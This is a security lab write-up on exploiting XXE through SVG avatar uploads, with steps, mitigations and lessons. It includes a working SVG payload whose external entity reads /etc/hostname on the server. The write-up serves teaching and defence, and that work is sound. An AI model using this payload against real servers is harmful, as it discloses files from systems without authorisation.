# XXE - SVG Image Upload

## Vulnerability Name

XXE file disclosure through SVG avatar processing.

## Description

The comment avatar upload feature processed SVG images with an XML-capable image library. A crafted SVG declared an external entity for `file:///etc/hostname` and rendered it inside a text element. After server-side processing, the generated avatar image displayed the hostname, which was submitted as the lab solution.

## Exploitation Steps

1. Created an SVG file containing a `DOCTYPE` external entity for `/etc/hostname`.
2. Uploaded the SVG as a comment avatar through Burp's browser.
3. Checked the upload request in Burp Proxy to confirm the SVG reached the server.
4. Opened the processed avatar image and read the rendered hostname.
5. Submitted the hostname as the solution and confirmed the lab banner changed to `Solved`.

## Payloads Used

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]>
<svg width="500px" height="80px" xmlns="http://www.w3.org/2000/svg" version="1.1">
  <rect width="100%" height="100%" fill="white"/>
  <text font-size="24" fill="black" x="5" y="35">&xxe;</text>
</svg>
```

Observed hostname:

```text
92d5122058a3
```

## Mitigation Techniques

1. Disable DTDs and external entities in XML-capable image processors.
2. Sanitize or rasterize uploaded SVGs in a hardened, isolated service.
3. Restrict accepted avatar formats to safe raster image types when SVG is not required.
4. Store uploads outside privileged runtime paths.
5. Run image processing with least-privilege file-system permissions.

## Key Learnings

XXE attack surface includes file upload parsers. SVG is XML, so avatar or document processing can be just as sensitive as API XML parsing.
